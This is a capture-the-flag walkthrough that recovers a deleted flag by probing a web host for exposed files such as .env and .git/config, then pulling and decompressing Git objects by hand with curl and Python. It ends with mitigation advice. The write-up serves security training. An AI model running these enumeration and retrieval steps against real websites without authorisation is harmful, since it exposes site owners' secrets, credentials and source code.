

<br>

<div align="center">
  <h1>🔍 Sensitive Data Exposure Walkthrough 🔍</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Web Security | <b>Difficulty:</b> Medium</p>
  <p><i>Date Completed: 25 September 2026</i></p>
</div>

---

## 🎯 Objective
> **Find exposed credentials, secrets, configuration files, or other sensitive information that is publicly accessible and use them to recover the flag. In this challenge, an exposed `.git` directory allows us to traverse the repository history manually and recover deleted sensitive data.**

<br>

## 🛠️ Tools Used
| Tool | Purpose |
| :--- | :--- |
| **Nmap** | Port scanning and initial service fingerprinting. |
| **Feroxbuster** | High-performance content and directory brute-forcing. |
| **cURL** | Manual HTTP interaction and Git object retrieval. |
| **Python 3 (`zlib`)** | Decompressing raw Git commit, tree, and blob objects. |

<br>

---

## 🔍 1. Reconnaissance & Enumeration

### 🌐 Network Enumeration
An initial `nmap` scan reveals a web server running behind an Nginx reverse proxy:

```bash
nmap -Pn -sV ctf-amar2244-sensitive-data-exposure-0736ba4b.challenges.pentestgarage.com
```

**Results:**
- `80/tcp`  open http   nginx (reverse proxy)
- `443/tcp` open https  nginx (reverse proxy)

### 📂 Web & Directory Enumeration
Checking the homepage yields a simple *"Under Construction!"* message and no useful source code. Directory brute-forcing using `feroxbuster` didn't yield any standard directories:

```bash
export TARGET="http://ctf-amar2244-sensitive-data-exposure-0736ba4b.challenges.pentestgarage.com"
feroxbuster -u "$TARGET" -x php,txt,bak,zip,env,conf
```

### 🕵️ Sensitive File Discovery
We check for common exposed configuration files and directories using a bash loop:

```bash
for f in .env .env.bak config.php database.php backup.zip backup.sql .git/config; do
  echo "===== $f ====="
  curl -s -o /dev/null -w "%{http_code}\n" "$TARGET/$f"
done
```

**Findings:**
- `/.git/config` returned `200 OK`. The Git repository metadata is publicly exposed, but directory listing is blocked (`HTTP 403 Forbidden`). We must reconstruct and retrieve the Git objects manually.

<br>

---

## 🚪 2. Exploitation: Manual Git History Extraction

Because directory listing is disabled, automated dumping tools fail. We can manually reconstruct the Git object tree by inspecting Git's internal object structure.

### 🧩 Step 1: Confirm Git Exposure
Reading `.git/config` confirms the repository format and core settings:

```bash
curl -s "$TARGET/.git/config"
```
*Output: `[core] repositoryformatversion = 0 ...`*

### 🌿 Step 2: Identify Active Branch (HEAD)
We identify the active branch reference:

```bash
curl -s "$TARGET/.git/HEAD"
```
*Output: `ref: refs/heads/master`*

### 📌 Step 3: Retrieve the Latest Commit Hash
Query the ref file corresponding to `refs/heads/master`:

```bash
curl -s "$TARGET/.git/refs/heads/master"
```
*Output: `270c9d06a04abae4ffcc10250f2c04054bf732be`*

### 📦 Step 4: Download and Decompress the Commit Object
Git objects are stored as zlib-compressed files under `.git/objects/<first-2-hex>/<remaining-38-hex>`. We download the latest commit object and decompress it using Python:

```bash
curl -s "$TARGET/.git/objects/27/0c9d06a04abae4ffcc10250f2c04054bf732be" -o commit.obj
python3 -c "import zlib; print(zlib.decompress(open('commit.obj','rb').read()).decode())"
```

**Decompressed Output:**
```text
tree fd4589d2d258aa20374497306e398aa2b157a7dc
parent b2b83664f8673ac39c1f2a55e8ca837a2ae333c4
author ...
committer ...

removed sensitive data leak
```
*The commit message explicitly states: `removed sensitive data leak`! The sensitive data was committed previously, so we inspect the parent commit.*

### ⏪ Step 5: Download and Decompress the Parent Commit
We download the parent commit (`b2b83664f8673ac39c1f2a55e8ca837a2ae333c4`):

```bash
curl -s "$TARGET/.git/objects/b2/b83664f8673ac39c1f2a55e8ca837a2ae333c4" -o parent.obj
python3 -c "import zlib; print(zlib.decompress(open('parent.obj','rb').read()).decode())"
```

**Output:**
```text
tree a3cb0d835d84292277e97e82807366b7e7285ab2
```

### 🌲 Step 6: Extract the Parent Tree Object
We retrieve the tree object `a3cb0d835d84292277e97e82807366b7e7285ab2` to see what files existed before the deletion:

```bash
curl -s "$TARGET/.git/objects/a3/cb0d835d84292277e97e82807366b7e7285ab2" -o tree.obj
python3 -c "import zlib; print(zlib.decompress(open('tree.obj','rb').read()))"
```

The tree reveals two files: `index.html` and `flag.txt` with blob hash `acbf8768602df6ae97586038818995405083a624`.

### 🚩 Step 7: Retrieve the Flag Blob
We download the blob object corresponding to `flag.txt` and decompress it to reveal the secret:

```bash
curl -s "$TARGET/.git/objects/ac/bf8768602df6ae97586038818995405083a624" -o flag.obj
python3 -c "import zlib; print(zlib.decompress(open('flag.obj','rb').read()).decode())"
```

<br>

---

## 🏁 3. Flags

- **Flag:** `ctf{k33ping_g!t_rep0sit0ry_0n_w3bs!ites_lead5_t0_information_l3ak}`

<br>

---

## 🛡️ 4. Vulnerability & Mitigation

<details>
<summary><b>Click to expand vulnerability details & mitigation guide</b></summary>
<br>

**The Vulnerability:**
The web server publicly exposed the `.git` directory. Even when directory index listing is disabled (`403 Forbidden`), attackers can reconstruct and traverse commit histories by walking references (`HEAD` -> `refs/heads/master` -> `commit` -> `tree` -> `blob`).

**Impact:**
Attackers can recover removed sensitive files, passwords, API tokens, and complete source code, leading to critical confidentiality compromises.

**Mitigation:**
1. **Block access to hidden VCS directories in web server configuration:**
   ```nginx
   # Nginx
   location ~ /\.git {
       deny all;
       return 404;
   }
   ```
   ```apache
   # Apache (.htaccess or httpd.conf)
   <DirectoryMatch "^\.|\/\.">
       Require all denied
   </DirectoryMatch>
   ```
2. **Exclude `.git` directories from production deployments:**
   Use deployment pipelines or export tools that exclude version control metadata (e.g., `git archive` or `rsync --exclude='.git'`).
3. **Purge Secrets from History:**
   If secrets are accidentally committed, removing them in a subsequent commit does not eliminate them. The history must be rewritten using `git filter-repo` or BFG Repo-Cleaner, and the compromised secrets must be revoked immediately.
</details>

<br>

---

## 🧠 5. Key Learnings & Takeaways
- **Git History is Permanent by Default:** Removing a file in Git merely creates a new snapshot; all prior versions remain accessible in object storage.
- **Directory Listing Isn't Security:** Disabling directory browsing only prevents index rendering—deterministic file naming structures like Git allow full reconstruction.
- **Automated vs. Manual Enumeration:** Understanding underlying protocols and object models (like Git's zlib-compressed trees and blobs) allows penetration testers to exploit vulnerabilities even when automated tools fail.

---
<div align="center">
  <i>Walkthrough updated on 25 September 2026.</i>
</div>
